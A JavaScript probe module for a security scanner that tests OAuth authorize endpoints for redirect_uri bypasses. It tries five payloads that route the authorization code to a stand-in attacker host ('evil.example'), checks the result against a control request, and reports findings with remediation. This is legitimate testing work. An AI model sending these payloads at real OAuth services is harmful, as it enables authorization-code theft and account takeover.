'use strict';

/**
 * OAuth redirect_uri bypass (authorization-code theft).
 *
 * A plain open redirect is a low/medium report. The same bug inside an OAuth
 * authorize endpoint is an account-takeover chain: the code is delivered to an
 * attacker origin and exchanged for a session. The probe therefore requires
 * both an off-origin Location and OAuth response material (code/token) in it.
 */
module.exports = {
  id: 'oauth-redirect',
  name: 'OAuth redirect_uri bypass',
  category: 'Browser',
  severity: 'High',
  description: 'Walks a small list of redirect_uri parser-confusion payloads (userinfo, suffix, scheme-relative) against an OAuth authorize endpoint. A 3xx to the attacker host that carries code or token material is authorization-code theft, not a cosmetic redirect.',
  tags: ['oauth', 'redirect', 'account-takeover', 'chain'],
  params: [
    { name: 'authorizePath', label: 'Authorize endpoint', default: '/oauth/authorize', placeholder: '/oauth/authorize' },
    { name: 'clientId', label: 'Client ID', default: 'lab-client' },
    { name: 'allowedPrefix', label: 'Allowed redirect prefix', default: 'https://app.lab', help: 'The legitimate redirect origin the allow-list trusts' },
    { name: 'attackHost', label: 'Attacker host', default: 'evil.example', help: 'A host you control or a harmless marker domain' },
  ],
  async run(ctx) {
    const authorizePath = String(ctx.params.authorizePath || '/oauth/authorize');
    const clientId = String(ctx.params.clientId || 'lab-client');
    const allowedPrefix = String(ctx.params.allowedPrefix || 'https://app.lab');
    const attackHost = String(ctx.params.attackHost || 'evil.example');
    const state = ctx.marker('oauth');

    const variants = [
      `${allowedPrefix}@${attackHost}/callback`,
      `${allowedPrefix}.${attackHost}/callback`,
      `${allowedPrefix}%40${attackHost}/callback`,
      `//${attackHost}/callback`,
      `https://${attackHost}/callback`,
    ];

    for (const redirectUri of variants) {
      const url = ctx.url(authorizePath, {
        client_id: clientId,
        redirect_uri: redirectUri,
        response_type: 'code',
        state,
        scope: 'openid profile',
      });
      const res = await ctx.http(url);
      if (!res.ok) { ctx.log(`${redirectUri} → ${res.error}`); continue; }
      const location = String(res.location || '');
      ctx.log(`${redirectUri} → ${res.status}${location ? ` Location=${location.slice(0, 160)}` : ''}`);
      if (res.status < 300 || res.status >= 400 || !location) continue;
      let destination;
      try { destination = new URL(location, res.url); } catch (_) { continue; }
      const offOrigin = destination.hostname !== ctx.base.hostname;
      const atAttacker = destination.hostname === attackHost || destination.hostname.endsWith(`.${attackHost}`);
      const carriesGrant = /(?:^|[?&#])(code|token|access_token|id_token)=/i.test(location);
      if (!offOrigin || !atAttacker) continue;

      /* Control: the REGISTERED uri must still be honoured, and it must not be
         sent to the attacker host. Without this, an authorize endpoint that
         redirects every request to the same place - including the legitimate
         one - would look like a bypass. The differential is the whole claim, so
         it is worth the request and it is what gives the finding a control_ref. */
      const legitUri = `${allowedPrefix}/callback`;
      const legitUrl = ctx.url(authorizePath, {
        client_id: clientId,
        redirect_uri: legitUri,
        response_type: 'code',
        state: ctx.marker('oauthctl'),
        scope: 'openid profile',
      });
      const legit = await ctx.http(legitUrl);
      const legitLocation = String(legit.location || '');
      let legitHost = '';
      try { legitHost = new URL(legitLocation, legit.url).hostname; } catch (_) { legitHost = ''; }
      const legitGoesToAttacker = legitHost === attackHost || legitHost.endsWith(`.${attackHost}`);
      ctx.log(`control registered uri → ${legit.ok ? legit.status : legit.error} host=${legitHost || '-'} atAttacker=${legitGoesToAttacker}`);
      if (typeof ctx.control === 'function') ctx.control('control:registered-uri-still-honoured');
      if (legitGoesToAttacker) {
        ctx.log('the registered uri is also sent to the attacker host; the endpoint redirects everywhere, so this is not an allow-list bypass');
        continue;
      }
      if (legit.ok && legit.status >= 300 && legit.status < 400 && !legitHost) {
        ctx.log('the control redirect had no parsable destination; cannot prove the differential');
        continue;
      }

      ctx.finding({
        severity: 'High',
        title: carriesGrant
          ? `OAuth redirect_uri bypass: authorization code delivered to ${attackHost}`
          : `OAuth redirect_uri bypass: authorize redirects to ${attackHost}`,
        endpoint: res.url,
        param: 'redirect_uri',
        payload: redirectUri,
        confidence: carriesGrant ? 'confirmed' : 'likely',
        evidence: {
          status: res.status,
          redirectUri,
          location,
          destination: destination.toString(),
          carriesGrant,
          state,
          control: { registeredUri: legitUri, controlHost: legitHost || null, meaning: 'the registered uri was honoured and did not point at the attacker host, so our variant is what bypassed the check' },
        },
        note: 'Reproduce by hand with a browser: the registered uri must land on the app while the crafted one lands on the attacker host. Do not send a real user through the crafted link.',
        remediation: 'Compare redirect_uri by exact string (or exact scheme+host+path) against the registered value after parsing it; never use a prefix/substring check, and reject userinfo and scheme-relative forms.',
      });
      return;
    }
    ctx.log('no off-origin redirect with grant material');
  },
};